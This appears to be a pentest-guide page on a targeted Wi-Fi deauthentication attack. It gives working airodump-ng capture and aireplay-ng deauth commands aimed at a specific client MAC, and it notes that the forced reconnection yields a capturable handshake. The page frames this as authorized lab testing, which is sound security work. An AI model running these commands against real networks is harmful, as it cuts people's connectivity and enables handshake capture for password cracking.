---
description: Validate an authorized client's resilience to controlled deauthentication.
icon: bolt
---

# Targeted Deauthentication Attack

This test verifies how a lab client responds to controlled deauthentication. It requires explicit authorization for the access point and client.

{% hint style="danger" %}
Deauthentication interrupts connectivity. Never send it to networks or devices outside your authorization.
{% endhint %}

### Prepare the capture

Capture traffic for the authorized ESSID on its channel:

```bash
airodump-ng --channel 11 -w CAPTURE --essid WIFI wlan0mon
```

<figure><img src="../../../.gitbook/assets/{920509CB-C5F7-400E-B9C8-EDBF3048B826}.png" alt=""><figcaption></figcaption></figure>

### Identify the lab client

Review the client table and confirm that the station is in scope. The frame counter helps identify recent activity.

```bash
46:E9:89:14:07:36
```

### Run a limited test

Send a limited number of frames to the authorized client. Replace the example values with lab values.

```bash
aireplay-ng --deauth 10 -e ATIC2 -c 46:E9:89:14:07:36 wlan0mon
```

The test temporarily disconnects the client. The reconnection can generate a handshake for capture validation.

<figure><img src="../../../.gitbook/assets/{6F544BDD-3DAC-4382-8DB3-8DA6D6EA1D11}.png" alt=""><figcaption></figcaption></figure>
